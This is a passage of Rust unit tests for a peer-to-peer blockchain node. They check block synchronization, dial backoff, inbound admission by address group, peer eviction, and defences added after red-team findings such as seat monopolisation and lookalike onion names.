        // that passed by accident would prove nothing.
        //
        // The counter looks at **compact** blocks: since header-based
        // synchronization requests compact announcements rather than full
        // bodies, no `block` message travels anymore during catch-up. This is
        // the intended behavior, and this assertion locks it in.
        let compacts = b.stats.compacts_received.load(Ordering::Relaxed);
        assert!(
            compacts >= 12,
            "only {compacts} compact announcements received over the wire"
        );
        assert!(
            b.stats.blocks_accepted.load(Ordering::Relaxed) >= 12,
            "blocks received but not accepted"
        );
        // A fresh node has nothing in its mempool: each block therefore
        // required a round trip. The gain of compact relay is measured in
        // steady state, not during the initial catch-up.
        assert_eq!(
            b.stats.compacts_without_round_trip.load(Ordering::Relaxed),
            12,
            "blocks without transactions are reconstructed without a round trip"
        );
        a.shutdown();
        b.shutdown();
    }

    /// The cap on bodies in flight must not stop the synchronization.
    ///
    /// With at most sixteen bodies in flight per peer, a catch-up of more than
    /// sixteen blocks only holds if each body received makes us request the
    /// next one. Three and a half caps: enough to go through several waves,
    /// and for the header re-request on a drained queue to be exercised too.
    #[test]
    fn sync_continues_beyond_the_bodies_in_flight() {
        let (a, b) = node_pair();
        let target = MAX_BODIES_IN_FLIGHT * 3 + MAX_BODIES_IN_FLIGHT / 2;
        mine(&a, target);
        assert_eq!(a.height(), target as u64);

        let addr = a.listen("127.0.0.1:0").expect("listen");
        b.connect(addr).expect("connection");

        assert!(
            wait_until(|| b.height() == target as u64, 30),
            "b stayed at height {} out of {target}: the synchronization \
             stopped at the cap on bodies in flight",
            b.height()
        );
        assert_eq!(b.tip_id(), a.tip_id(), "the tips must match");
        // And never more than the in-flight cap toward this peer.
        let in_flight = {
            let g = b.shared.lock().unwrap();
            g.peers
                .values()
                .map(|p| p.requested_bodies.len())
                .max()
                .unwrap_or(0)
        };
        assert!(
            in_flight <= MAX_BODIES_IN_FLIGHT,
            "{in_flight} bodies in flight"
        );
        a.shutdown();
        b.shutdown();
    }

    /// A fake peer, to test admission on addresses that a machine without
    /// IPv6 cannot open. The socket is real — a `Peer` holds one — but the
    /// address is whatever we want.
    pub(super) fn fake_peer(n: &Node, id: u64, addr: SocketAddr, outbound: bool) {
        let listener = TcpListener::bind("127.0.0.1:0").expect("listen");
        let stream = TcpStream::connect(listener.local_addr().unwrap()).expect("socket");
        let mut g = n.shared.lock().unwrap();
        g.peers.insert(
            id,
            Peer {
                addr,
                writer: Outbox::start(stream).unwrap(),
                rx: Arc::default(),
                outbound,
                snapshot_bucket: TokenBucket::new(Instant::now()),
                tx_bucket: TokenBucket::for_transactions(Instant::now()),
                cmpct_bucket: TokenBucket::for_compact_announcements(Instant::now()),
                user_agent: String::new(),
                channels: false,
                chan_bucket: TokenBucket::for_channel_messages(Instant::now()),
                reach_bucket: TokenBucket::for_reach_messages(Instant::now()),
                ping_bucket: TokenBucket::for_pings(Instant::now()),
                getdata_bucket: TokenBucket::for_getdata(Instant::now()),
                last_useful: None,
                last_block: None,
                deep_forks: 0,
                headers_bucket: TokenBucket::for_header_requests(Instant::now()),
                addr_bucket: TokenBucket::for_addresses(Instant::now()),
                addr_added: 0,
                onion_added: 0,
                expected_headers: 0,
                headers_asked: None,
                headers_renewed: None,
                requested_bodies: HashMap::new(),
                bodies_to_request: VecDeque::new(),
                more_expected: false,
                headers_owed: false,
                version_received: false,
                version_sent: outbound,
                handshaked: false,
                ban_score: 0,
                start_height: 0,
                pending: HashMap::new(),
                consecutive_orphans: 0,
                mempool_offered: false,
                version: 0,
                remote_nonce: None,
                last_received: Instant::now(),
                last_delivered: Instant::now(),
                body_overdue_rounds: 0,
                last_body_delivered: Instant::now(),
                late_bodies: VecDeque::new(),
                pending_ping: None,
                requested_txs: HashMap::new(),
                announced_waiting: VecDeque::new(),
                connected_at: Instant::now(),
            },
        );
    }

    /// An entry point we dialed gets ninety seconds to answer our handshake;
    /// any other connection, inbound or to an address from gossip, thirty.
    #[test]
    fn an_entry_point_gets_ninety_seconds_to_introduce_itself() {
        let n = node();
        let entry: SocketAddr = "203.0.113.7:21021".parse().unwrap();
        let gossip: SocketAddr = "198.51.100.8:21021".parse().unwrap();
        let inbound: SocketAddr = "192.0.2.9:40000".parse().unwrap();
        n.note_entry_point(entry);
        fake_peer(&n, 1, entry, true);
        fake_peer(&n, 2, gossip, true);
        fake_peer(&n, 3, inbound, false);
        let opened = |ago: Duration| {
            let at = Instant::now().checked_sub(ago).expect("clock");
            for p in n.shared.lock().unwrap().peers.values_mut() {
                p.connected_at = at;
            }
        };
        let alive = || {
            let mut ids: Vec<u64> = n.shared.lock().unwrap().peers.keys().copied().collect();
            ids.sort_unstable();
            ids
        };
        opened(HANDSHAKE_TIMEOUT + Duration::from_secs(1));
        assert_eq!(n.maintain_peers(), 2);
        assert_eq!(alive(), vec![1], "only the entry point waits longer");
        opened(HANDSHAKE_TIMEOUT_ENTRY + Duration::from_secs(1));
        assert_eq!(n.maintain_peers(), 1);
        assert!(alive().is_empty(), "but not for ever");
    }

    /// Moves every redial wait of `n` back by `d`: as if `d` had passed.
    fn pass_time(n: &Node, d: Duration) {
        for b in n.shared.lock().unwrap().entry_backoff.values_mut() {
            b.not_before = b.not_before.checked_sub(d).expect("clock");
        }
    }

    fn postponed(r: std::io::Result<u64>) -> bool {
        matches!(r, Err(e) if e.to_string() == DIAL_POSTPONED)
    }

    /// An entry point that refused us for its household's arrivals is not
    /// called again within the minute it asked for: up to 0.6.4 the next
    /// round of the loop called it fifteen seconds later, and each call was
    /// one more arrival of the household there.
    #[test]
    fn a_refused_entry_point_is_not_redialed_at_once() {
        use std::io::Write;
        let entry = TcpListener::bind("127.0.0.1:0").unwrap();
        let addr = entry.local_addr().unwrap();
        let calls = Arc::new(AtomicU64::new(0));
        let c = calls.clone();
        std::thread::spawn(move || {
            for s in entry.incoming() {
                let Ok(mut s) = s else { break };
                c.fetch_add(1, Ordering::Relaxed);
                let refusal = Message::Reject {
                    command: "version".into(),
                    reason: REFUSED_GROUP_ARRIVALS.into(),
                };
                let _ = s.write_all(&refusal.frame(magic_for(NETWORK)));
                let _ = s.shutdown(std::net::Shutdown::Write);
                // Read what the caller sends until it hangs up: a close
                // while it still sends would be a reset.
                let _ = s.set_read_timeout(Some(Duration::from_secs(3)));
                let mut sink = [0u8; 1024];
                while matches!(s.read(&mut sink), Ok(k) if k > 0) {}
            }
        });
        let n = node();
        n.note_entry_point(addr);
        n.connect(addr).expect("first call");
        assert!(wait_until(|| calls.load(Ordering::Relaxed) == 1, 5));
        assert!(wait_until(|| n.peer_count() == 0, 5), "refused");
        assert!(n.entry_refusal(REFUSED_GROUP_ARRIVALS).is_some());
        assert!(postponed(n.connect(addr)), "called again at once");
        pass_time(&n, REFUSED_ARRIVALS_WAIT - Duration::from_secs(1));
        assert!(postponed(n.connect(addr)), "called again within the minute");
        pass_time(&n, REFUSED_ARRIVALS_JITTER + Duration::from_secs(2));
        n.connect(addr).expect("called again once the wait is over");
        assert!(wait_until(|| calls.load(Ordering::Relaxed) == 2, 5));
        assert_eq!(
            calls.load(Ordering::Relaxed),
            2,
            "postponed dials open no socket"
        );
        n.shutdown();
    }

    /// The wait doubles at each failure in a row from fifteen seconds, up to
    /// four minutes, plus at most a quarter.
    #[test]
    fn the_wait_doubles_and_is_capped() {
        let secs = |n: u8, r: u64| dial_wait(n, r).as_secs_f64();
        let waits: Vec<f64> = (1..=8).map(|n| secs(n, 0)).collect();
        assert_eq!(
            waits,
            vec![15.0, 30.0, 60.0, 120.0, 240.0, 240.0, 240.0, 240.0]
        );
        assert_eq!(secs(u8::MAX, 0), 240.0);
        for r in [1, 7_777, 59_999, u64::MAX] {
            for n in 1..=8 {
                assert!(secs(n, r) >= waits[n as usize - 1]);
                assert!(secs(n, r) <= waits[n as usize - 1] * 1.25);
            }
        }
        // Through the node: each failure in a row waits longer.
        let n = node();
        let entry: SocketAddr = "203.0.113.7:21021".parse().unwrap();
        n.note_entry_point(entry);
        let now = Instant::now();
        let mut last = Duration::ZERO;
        for k in 1..=6u8 {
            n.note_link_failed(entry, now);
            let b = n.shared.lock().unwrap().entry_backoff[&entry];
            assert_eq!(b.failures, k);
            let wait = b.not_before.saturating_duration_since(now);
            assert!(wait >= last && wait <= DIAL_BACKOFF_MAX * 5 / 4, "{wait:?}");
            last = wait;
        }
        assert!(last >= DIAL_BACKOFF_MAX);
    }

    /// An address the operator configured for Tor waits one minute at most,
    /// whatever its failures and refusals.
    #[test]
    fn a_configured_address_waits_a_minute_at_most() {
        let n = node();
        let configured: SocketAddr = "203.0.113.7:21021".parse().unwrap();
        n.set_configured_targets(vec![configured]);
        let now = Instant::now();
        for _ in 0..6 {
            n.note_link_failed(configured, now);
        }
        {
            let mut g = n.shared.lock().unwrap();
            let wait = refusal_wait(REFUSED_GROUP_FULL, jitter_seed());
            n.delay_dial(&mut g, configured, now, false, wait);
        }
        let b = n.shared.lock().unwrap().entry_backoff[&configured];
        assert_eq!(b.failures, 6);
        assert!(
            b.not_before.saturating_duration_since(now) <= CONFIGURED_DIAL_WAIT_MAX,
            "{:?}",
            b.not_before.saturating_duration_since(now)
        );
        assert!(n.dial_postponed(configured, now + CONFIGURED_DIAL_WAIT_MAX / 2));
        assert!(!n.dial_postponed(configured, now + CONFIGURED_DIAL_WAIT_MAX));
    }

    /// A link to an entry point that lasted is a success: the wait is
    /// cleared. One that ended early is one more failure.
    #[test]
    fn a_stable_link_clears_the_wait() {
        let n = node();
        let entry: SocketAddr = "203.0.113.7:21021".parse().unwrap();
        n.note_entry_point(entry);
        n.note_link_failed(entry, Instant::now());
        let link = |id: u64, lasted: Duration| {
            fake_peer(&n, id, entry, true);
            let mut g = n.shared.lock().unwrap();
            let p = g.peers.get_mut(&id).unwrap();
            p.handshaked = true;
            p.connected_at = Instant::now().checked_sub(lasted).expect("clock");
        };
        link(1, ENTRY_LINK_STABLE + Duration::from_secs(1));
        n.disconnect(1);
        assert!(n.shared.lock().unwrap().entry_backoff.is_empty(), "cleared");
        assert!(!n.dial_postponed(entry, Instant::now()));
        link(2, Duration::from_secs(10));
        n.disconnect(2);
        assert_eq!(n.shared.lock().unwrap().entry_backoff[&entry].failures, 1);
        assert!(n.dial_postponed(entry, Instant::now()));
    }

    /// Eight nodes of one household, all failing against one entry point that
    /// takes six arrivals a minute from it: once the waits have grown, their
    /// calls stay well within the limit on average, where 0.6.4 made
    /// thirty-two a minute.
    #[test]
    fn a_household_stays_under_the_arrival_limit() {
        let entry: SocketAddr = "203.0.113.7:21021".parse().unwrap();
        let household: Vec<Node> = (0..8).map(|_| node()).collect();
        for n in &household {
            n.note_entry_point(entry);
        }
        let start = Instant::now();
        let mut arrivals: Vec<Duration> = Vec::new();
        // The node's loop dials every fifteen seconds; ten minutes.
        for round in 0..40u32 {
            let t = Duration::from_secs(15) * round;
            let now = start + t;
            for n in &household {
                if n.dial_postponed(entry, now) {
                    continue;
                }
                arrivals.push(t);
                let recent = arrivals
                    .iter()
                    .filter(|a| t.saturating_sub(**a) < INBOUND_ARRIVALS_WINDOW)
                    .count();
                let mut g = n.shared.lock().unwrap();
                if recent > INBOUND_ARRIVALS_PER_GROUP {
                    let wait = refusal_wait(REFUSED_GROUP_ARRIVALS, jitter_seed());
                    n.delay_dial(&mut g, entry, now, false, wait);
                }
                // Refused, or a handshake never answered: the link fails.
                n.delay_dial(&mut g, entry, now, true, Duration::ZERO);
            }
        }
        let per_minute: Vec<usize> = (0..10u64)
            .map(|m| arrivals.iter().filter(|a| a.as_secs() / 60 == m).count())
            .collect();
        // The first minutes pay for eight nodes starting at once. Then the
        // calls average about two a minute (eight nodes, a wait of four
        // minutes at most); nodes failing at the same round can still fall
        // in the same minute, and the entry point refuses the seventh and
        // eighth for a minute: a burst, not a lock-out.
        let settled: usize = per_minute[4..].iter().sum();
        assert!(
            settled <= INBOUND_ARRIVALS_PER_GROUP / 2 * 6,
            "{settled} arrivals in minutes 4 to 9 ({per_minute:?})"
        );
        assert!(per_minute[4..].iter().all(|c| *c <= household.len()));
        assert!(arrivals.len() <= 8 * 40 / 4, "{per_minute:?}");
    }

    /// An address learned from gossip is dialed as before: no wait.
    #[test]
    fn an_address_from_gossip_is_not_concerned() {
        let closed = TcpListener::bind("127.0.0.1:0").unwrap();
        let addr = closed.local_addr().unwrap();
        drop(closed);
        let n = node();
        for _ in 0..3 {
            let r = n.connect(addr);
            assert!(r.is_err() && !postponed(r), "a gossip address postponed");
        }
        assert!(n.shared.lock().unwrap().entry_backoff.is_empty());
        // The same address, as an entry point.
        n.note_entry_point(addr);
        assert!(!postponed(n.connect(addr)));
        assert!(postponed(n.connect(addr)));
    }

    /// Group diversity also applies to IPv6 inbound connections.
    ///
    /// The per-group cap was only computed for IPv4: a single `/64` could
    /// occupy every inbound slot of a node listening on IPv6. The test machine
    /// has no IPv6 and cannot open an IPv6 socket: we test the admission rule
    /// on peers with a chosen address.
    #[test]
    fn admission_also_bounds_ipv6_inbound() {
        let a = node();
        let same_64 =
            |k: u16| -> SocketAddr { format!("[2001:db8:1:2::{k:x}]:21021").parse().unwrap() };
        for k in 0..INBOUND_PER_GROUP as u16 {
            assert!(
                a.admit_inbound(Some(same_64(k + 1))),
                "connection number {} from the /64 must get through",
                k + 1
            );
            fake_peer(&a, 100 + u64::from(k), same_64(k + 1), false);
        }
        assert!(
            !a.admit_inbound(Some(same_64(0x99))),
            "a whole /64 must be bounded to {INBOUND_PER_GROUP} inbound connections, \
             like a /16 in IPv4"
        );
        // Another /64 of the same /48 is another group.
        let other_64: SocketAddr = "[2001:db8:1:3::1]:21021".parse().unwrap();
        assert!(
            a.admit_inbound(Some(other_64)),
            "another /64 must remain admitted"
        );
        // An IPv4 address presented as IPv6 counts with the IPv4 addresses of
        // its /16, not in a /64 shared by the whole v4 Internet.
        for k in 0..INBOUND_PER_GROUP as u16 {
            let v4: SocketAddr = format!("203.0.113.{}:21021", k + 1).parse().unwrap();
            fake_peer(&a, 200 + u64::from(k), v4, false);
        }
        let mapped: SocketAddr = "[::ffff:203.0.113.77]:21021".parse().unwrap();
        assert!(
            !a.admit_inbound(Some(mapped)),
            "a mapped IPv4 address must be counted in its /16"
        );
        let mapped_elsewhere: SocketAddr = "[::ffff:198.51.100.1]:21021".parse().unwrap();
        assert!(
            a.admit_inbound(Some(mapped_elsewhere)),
            "a mapped IPv4 address from another /16 must get through"
        );
        // And loopback stays outside any group, in v6 as in v4.
        assert_eq!(inbound_group("[::1]:1".parse().unwrap()), None);
        a.shutdown();
    }

    /// What our own state refuses costs the sender nothing; what the block
    /// itself gets wrong still does.
    #[test]
    fn contextual_refusals_are_told_apart() {
        use crate::chain::ChainError as E;
        use crate::validate::ValidationError as V;
        for e in [
            E::BeyondFinality {
                depth: 900,
                max: 720,
            },
            E::InsufficientWorkForDepth { depth: 30 },
            E::UndoWindowTooShort {
                depth: 30,
                available: 2,
            },
            E::ForkPointNotFound { reach: 720 },
            E::SideBranchTooEasy { height: 9 },
            E::Validation(V::IncompleteHistory),
        ] {
            assert!(refusal_is_contextual(&e), "{e:?}");
        }
        let future = E::Validation(V::TimestampInFuture {
            limit: 1,
            received: 2,
        });
        assert!(refusal_is_contextual(&future));
        // A block dated with its parent's second, refused only by the rule
        // 0.5.4 brings in: a peer on 0.5.3 relays it in good faith.
        assert!(refusal_is_contextual(&E::Validation(
            V::TimestampNotAfterParent {
                parent: 5,
                received: 5,
            }
        )));
        // A block other than an anchored one is no honest peer's.
        assert!(!refusal_is_contextual(&E::Validation(V::NotTheAnchor {
            height: 9
        })));
        // One peer is no sign; two within the hour are, and the clock is late
        // by at least the smaller lead.
        let ahead = |secs: u64| {
            E::Validation(V::TimestampInFuture {
                limit: 1_000,
                received: 1_000 + secs,
            })
        };
        note_future_block(&ahead(400), Some(900_001));
        note_future_block(&ahead(500), Some(900_001));
        assert_eq!(clock_behind(), None, "the same peer twice is one sign");
        note_future_block(&ahead(600), None);
        assert_eq!(clock_behind(), None, "a peer that called in is no sign");
        note_future_block(&ahead(300), Some(900_002));
        assert_eq!(clock_behind(), Some(300));
        note_future_block(&E::Validation(V::BadParent), Some(900_003));
        assert_eq!(clock_behind(), Some(300), "other refusals are no sign");
        CLOCK_SIGNS.lock().unwrap().clear();
        assert!(!refusal_is_contextual(&E::Validation(V::BadParent)));
        assert!(!refusal_is_contextual(&E::UnknownParent(Hash256::ZERO)));
    }

    /// Completes a fake peer's handshake, sets when it connected and, if
    /// given, when it last brought something we kept. Instants are built
    /// forward from `base`: never before the machine started.
    fn settle_peer(n: &Node, id: u64, connected: Instant, useful: Option<Instant>) {
        let mut g = n.shared.lock().unwrap();
        let p = g.peers.get_mut(&id).expect("peer");
        p.handshaked = true;
        p.connected_at = connected;
        p.last_useful = useful;
    }

    /// A connection gets a burst of frames and a steady pace far above an
    /// honest peer's, and no more (red-team campaign 7, P4).
    #[test]
    fn a_flood_of_frames_ends_the_connection() {
        let t0 = Instant::now();
        // Before the handshake: a handful of frames, no more.
        let mut b = FrameBudget::new(t0);
        for _ in 0..FRAMES_BEFORE_HANDSHAKE {
            assert!(b.take(t0, || false));
        }
        assert!(!b.take(t0, || false), "no handshake, no burst");
        assert!(
            !b.take(t0 + Duration::from_secs(5), || false),
            "nor any refill"
        );
        // Handshake done: the burst, then the pace.
        let mut b = FrameBudget::new(t0);
        for _ in 0..FRAMES_BEFORE_HANDSHAKE + FRAME_BURST {
            assert!(b.take(t0, || true));
        }
        assert!(!b.take(t0, || true), "beyond the burst at once");
        let one_second = t0 + Duration::from_secs(1);
        for _ in 0..FRAMES_PER_SECOND {
            assert!(b.take(one_second, || true));
        }
        assert!(!b.take(one_second, || true));
    }

    /// A full node makes room for a newcomer at the expense of its most
    /// recent connection past its grace — never of a peer that recently
    /// brought something we kept, nor of the longest connected, nor of a
    /// newcomer within its first minute; a connection that never completed
    /// its handshake goes first; a delivery long past protects no more
    /// (red-team campaign 7).
    /// Red-team campaign 8 (arch2): six address groups held every inbound
    /// seat — three groups for the oldest and delivering protections, three
    /// redialing their seats before their first minute was up — and every
    /// newcomer in the clear was refused. Protection now goes to diverse
    /// groups, and a group holding several seats within their first minute
    /// gives one up to a newcomer from another group.
    #[test]
    fn a_few_address_groups_cannot_hold_every_seat_young() {
        let net = Network::Testnet;
        let a = Node::new(net, Chain::new(net, genesis_block(net)));
        let now = Instant::now();
        let Some(long_ago) = now.checked_sub(Duration::from_secs(3600)) else {
            return;
        };
        let inbound = (MAX_PEERS - RESERVED_OUTBOUND_SLOTS) as u64;
        let mut id = 0u64;
        for g in 1..=3u8 {
            for j in 1..=4u8 {
                id += 1;
                fake_peer(
                    &a,
                    id,
                    format!("45.{g}.0.{j}:21121").parse().unwrap(),
                    false,
                );
                let useful = if id > 8 {
                    now.checked_sub(Duration::from_secs(300))
                } else {
                    None
                };
                settle_peer(&a, id, long_ago + Duration::from_millis(id), useful);
            }
        }
        for g in 1..=3u8 {
            for j in 1..=4u8 {
                id += 1;
                fake_peer(
                    &a,
                    id,
                    format!("46.{g}.0.{j}:21121").parse().unwrap(),
                    false,
                );
                let k = u64::from((g - 1) * 4 + (j - 1));
                settle_peer(&a, id, now - Duration::from_secs(2 + 5 * k), None);
            }
        }
        assert_eq!(id, inbound);
        for k in [0u8, 7, 200] {
            let honest: SocketAddr = format!("203.{k}.113.7:50000").parse().unwrap();
            match a.inbound_decision(Some(honest)) {
                InboundDecision::Evict(gone) => {
                    assert!(gone >= 1 && gone <= inbound, "an occupant's seat: {gone}");
                }
                other => panic!("a newcomer from 203.{k}/16 was refused: {other:?}"),
            }
        }
        // A newcomer alone in its group, within its first minute, is not the
        // one a crowded group's arrival evicts.
        a.disconnect(inbound);
        let newcomer: SocketAddr = "203.9.113.7:50000".parse().unwrap();
        fake_peer(&a, 500, newcomer, false);
        settle_peer(&a, 500, Instant::now(), None);
        let rotating: SocketAddr = "46.3.0.9:21121".parse().unwrap();
        assert_ne!(
            a.inbound_decision(Some(rotating)),
            InboundDecision::Evict(500),
            "the newcomer keeps its seat"
        );
        a.shutdown();
    }

    #[test]
    fn one_young_seat_per_redialing_group_cannot_lock_the_entry() {
        let net = Network::Testnet;
        let a = Node::new(net, Chain::new(net, genesis_block(net)));
        let inbound = (MAX_PEERS - RESERVED_OUTBOUND_SLOTS) as u64;
        let now = Instant::now();
        // Every seat young, one per address group: nothing settled, no
        // crowded group.
        for id in 1..=inbound {
            let addr: SocketAddr = format!("47.{id}.0.1:21121").parse().unwrap();
            fake_peer(&a, id, addr, false);
            settle_peer(&a, id, now - Duration::from_secs(id), None);
        }
        let honest: SocketAddr = "203.77.113.7:50000".parse().unwrap();
        // Arrived once each: honest newcomers keep their first minute.
        assert_eq!(
            a.inbound_decision(Some(honest)),
            InboundDecision::Refuse("all inbound slots are taken")
        );
        // The same groups redialing every minute lose that grace.
        {
            let mut g = a.shared.lock().unwrap();
            for id in 1..=inbound {
                let addr: SocketAddr = format!("47.{id}.0.1:21121").parse().unwrap();
                let gr = inbound_group(addr).unwrap();
                let times: Vec<Instant> = (0..INBOUND_REDIALS as u64)
                    .filter_map(|k| now.checked_sub(Duration::from_secs(60 * k + 1)))
                    .collect();
                g.inbound_hangups.insert(gr, times);
            }
        }
        match a.inbound_decision(Some(honest)) {
            InboundDecision::Evict(gone) => assert!(gone >= 1 && gone <= inbound),
            other => panic!("a newcomer was refused by redialing groups: {other:?}"),
        }
        a.shutdown();
    }

    /// Red-team campaign 8, third round: counting a group's arrivals took
    /// the grace from an honest wallet this node had let go twice, which
    /// called again; only a caller's own hang-ups in its first minute count.
    #[test]
    fn an_honest_wallet_let_go_twice_keeps_its_first_minute() {
        let net = Network::Testnet;
        let a = Node::new(net, Chain::new(net, genesis_block(net)));
        let inbound = (MAX_PEERS - RESERVED_OUTBOUND_SLOTS) as u64;
        let now = Instant::now();
        // The clock of a machine started less than half an hour ago (a
        // Windows runner) cannot go that far back.
        if now.checked_sub(Duration::from_secs(1800)).is_none() {
            a.shutdown();
            return;
        }
        for id in 1..inbound {
            let addr: SocketAddr = format!("51.{id}.0.1:21121").parse().unwrap();
            fake_peer(&a, id, addr, false);
            settle_peer(&a, id, now - Duration::from_secs(300 + 60 * id), None);
        }
        // It arrived 9 and 4 minutes ago, let go each time, and once more now.
        let h: SocketAddr = "88.77.1.2:50001".parse().unwrap();
        fake_peer(&a, inbound, h, false);
        settle_peer(&a, inbound, now - Duration::from_secs(1), None);
        {
            let mut g = a.shared.lock().unwrap();
            let gr = inbound_group(h).unwrap();
            g.inbound_arrivals.insert(
                gr,
                vec![
                    now - Duration::from_secs(540),
                    now - Duration::from_secs(240),
                    now - Duration::from_secs(1),
                ],
            );
        }
        let other: SocketAddr = "203.0.113.9:40000".parse().unwrap();
        assert_ne!(
            a.inbound_decision(Some(other)),
            InboundDecision::Evict(inbound),
            "the honest wallet lost its seat one second after its handshake"
        );
        a.shutdown();
    }

    /// Red-team campaign 8, round 3b: an occupant that never hangs up, and
    /// whose group arrives again as its seat turns a minute old, made the
    /// node close the old seat itself: no hang-up was ever counted. Its own
    /// group replacing a seat under two minutes old now counts as one.
    #[test]
    fn a_group_renewing_its_own_young_seat_loses_the_grace() {
        let net = Network::Testnet;
        let a = Node::new(net, Chain::new(net, genesis_block(net)));
        let now = Instant::now();
        let Some(long_ago) = now.checked_sub(Duration::from_secs(3600)) else {
            return;
        };
        let mut id = 0u64;
        for k in 0..INBOUND_LOOPBACK_MAX as u64 {
            id += 1;
            fake_peer(
                &a,
                id,
                format!("127.0.0.1:{}", 40000 + k).parse().unwrap(),
                false,
            );
            settle_peer(&a, id, long_ago + Duration::from_millis(id), None);
        }
        for g in 1..=4u8 {
            for s in 1..=2u8 {
                id += 1;
                fake_peer(
                    &a,
                    id,
                    format!("46.{g}.0.{s}:21121").parse().unwrap(),
                    false,
                );
                settle_peer(
                    &a,
                    id,
                    long_ago + Duration::from_secs(60) + Duration::from_millis(id),
                    None,
                );
            }
        }
        let mut young = 0u64;
        for g in 1..=4u8 {
            id += 1;
            fake_peer(&a, id, format!("46.{g}.0.10:21121").parse().unwrap(), false);
            settle_peer(&a, id, now - Duration::from_secs(10 * u64::from(g)), None);
            if g == 1 {
                young = id;
            }
        }
        assert_eq!(id as usize, MAX_PEERS - RESERVED_OUTBOUND_SLOTS);
        let honest: SocketAddr = "203.0.113.7:50000".parse().unwrap();
        assert!(matches!(
            a.inbound_decision(Some(honest)),
            InboundDecision::Refuse(_)
        ));
        // Group 46.1 renews its seat twice, each time as it turns a minute.
        for round in 0..2u64 {
            settle_peer(&a, young, now - Duration::from_secs(61), None);
            let again: SocketAddr = format!("46.1.0.{}:21121", 11 + round).parse().unwrap();
            assert_eq!(
                a.inbound_decision(Some(again)),
                InboundDecision::Evict(young)
            );
            a.disconnect(young);
            id += 1;
            fake_peer(&a, id, again, false);
            settle_peer(&a, id, Instant::now(), None);
            young = id;
        }
        assert_eq!(
            a.inbound_decision(Some(honest)),
            InboundDecision::Evict(young),
            "the renewed seat has no grace left"
        );
        a.shutdown();
    }

    /// Red-team campaign 9: two onion names alike in the 28 bits of the
    /// former stand-in, one an entry point, the other an attacker's. The
    /// attacker's no longer counts as the entry point, nor passes for it in
    /// the nonce rule, nor takes its handshake.
    #[test]
    fn an_onion_name_alike_in_28_bits_no_longer_takes_an_entry_point_s_place() {
        const E: &str = "sxm4dtvws3po2jlygseb5bqrnpeseulqduksvkad4hv6pdfeprxr5nsd";
        const X: &str = "a2xkz4jamqrsypkyosizxpl6ms7yz4rku4rr4f2pp7rjaq7nyxwn66od";
        let label = |n: &str| crate::socks::Target::Name(format!("{n}.onion"), 21121).label();
        let version = |nonce: u64| Message::Version {
            version: PROTOCOL_VERSION,
            timestamp: unix_now(),
            nonce,
            user_agent: String::new(),
            start_height: 0,
        };
        let (le, lx) = (label(E), label(X));
        assert_ne!(le, lx);
        let n = node();
        n.set_proxy(Some("127.0.0.1:9".parse().unwrap()));
        n.set_configured_targets(vec![le]);
        fake_peer(&n, 7, lx, true);
        assert!(n.handle(7, version(0xE0E0)));
        assert!(!n.is_connected_to(le), "the entry point is still dialed");
        fake_peer(&n, 8, le, true);
        // X copied E's nonce: the duplicate dropped is X, not E.
        assert!(n.handle(8, version(0xE0E0)), "the entry point is kept");
        // The handshake at E is E's.
        let mk = |name: &str| crate::wire::OnionAddr {
            name: name.to_string(),
            port: 21121,
            last_seen: unix_now(),
        };
        let m = node();
        m.seed_onions(vec![(mk(X), 0), (mk(E), 0)]);
        fake_peer(&m, 9, le, true);
        assert!(m.handle(9, version(0x1234)));
        assert!(m.handle(9, Message::VerAck));
        let book = m.onion_entries();
        assert!(book.iter().any(|e| e.addr.name == E && e.answered));
        assert!(book.iter().any(|e| e.addr.name == X && !e.answered));
        n.shutdown();
        m.shutdown();
    }

    /// Red-team campaign 9: an address was proven by a bare TCP connection,
    /// which any listener gives, and its proof was lost at every reload. It
    /// is proven by a completed Q21 handshake, and kept across reloads.
    #[test]
    fn an_address_is_proven_by_a_handshake_and_keeps_it_across_a_reload() {
        let version = Message::Version {
            version: PROTOCOL_VERSION,
            timestamp: unix_now(),
            nonce: 0x5151,
            user_agent: String::new(),
            start_height: 0,
        };
        let a = crate::wire::NetAddr {
            ip: [93, 184, 216, 34],
            port: 21121,
            last_seen: unix_now(),
        };
        let n = node();
        assert_eq!(n.seed_addresses(&[a]), 1);
        let proven = |n: &Node| {
            n.address_entries()
                .iter()
                .find(|e| e.addr.ip == a.ip)
                .map_or(0, |e| e.last_success)
        };
        fake_peer(&n, 7, SocketAddr::from((a.ip, a.port)), true);
        assert!(n.handle(7, version));
        assert_eq!(proven(&n), 0, "a Version alone proves nothing");
        assert!(n.handle(7, Message::VerAck));
        let earned = proven(&n);
        assert!(earned > 0, "proven by the handshake");
        // Written, then reloaded by the next run: still proven.
        let saved = n.address_entries();
        let m = node();
        assert_eq!(m.seed_address_entries(&saved), 1);
        assert_eq!(proven(&m), earned);
        n.shutdown();
        m.shutdown();
    }

    /// A caller's hang-up within its first minute is counted for its group;
    /// one after its first minute, a peer we dialed, or a Tor arrival is not.
    #[test]
    fn only_young_callers_hanging_up_are_counted() {
        let net = Network::Testnet;
        let a = Node::new(net, Chain::new(net, genesis_block(net)));
        let now = Instant::now();
        let young: SocketAddr = "47.1.0.1:21121".parse().unwrap();
        let old: SocketAddr = "47.2.0.1:21121".parse().unwrap();
        let dialed: SocketAddr = "47.3.0.1:21121".parse().unwrap();
        let tor: SocketAddr = "127.0.0.1:40000".parse().unwrap();
        fake_peer(&a, 1, young, false);
        settle_peer(&a, 1, now - Duration::from_secs(10), None);
        fake_peer(&a, 2, old, false);
        settle_peer(&a, 2, now - Duration::from_secs(120), None);
        fake_peer(&a, 3, dialed, true);
        settle_peer(&a, 3, now - Duration::from_secs(10), None);
        fake_peer(&a, 4, tor, false);
        settle_peer(&a, 4, now - Duration::from_secs(10), None);
        for id in 1..=4 {
            a.note_young_hangup(id);
        }
        let g = a.shared.lock().unwrap();
        assert_eq!(g.inbound_hangups.len(), 1);
        assert_eq!(g.inbound_hangups[&inbound_group(young).unwrap()].len(), 1);
        drop(g);
        a.shutdown();
    }

    #[test]
    fn a_full_node_makes_room_but_keeps_its_best_peers() {
        let a = node();
        let inbound = (MAX_PEERS - RESERVED_OUTBOUND_SLOTS) as u64;
        // Everyone connected an hour ago, one millisecond apart.
        let Some(base) = Instant::now().checked_sub(Duration::from_secs(3600)) else {
            return;
        };
        let at = |k: u64| base + Duration::from_millis(k);
        for id in 1..=inbound {
            // Peers 13 to 16 share a group: four seats from one router.
            let addr: SocketAddr = if (13..=16).contains(&id) {
                format!("203.0.113.{id}:21021").parse().unwrap()
            } else {
                format!("10.{id}.0.1:21021").parse().unwrap()
            };
            fake_peer(&a, id, addr, false);
            settle_peer(&a, id, at(id), None);
        }
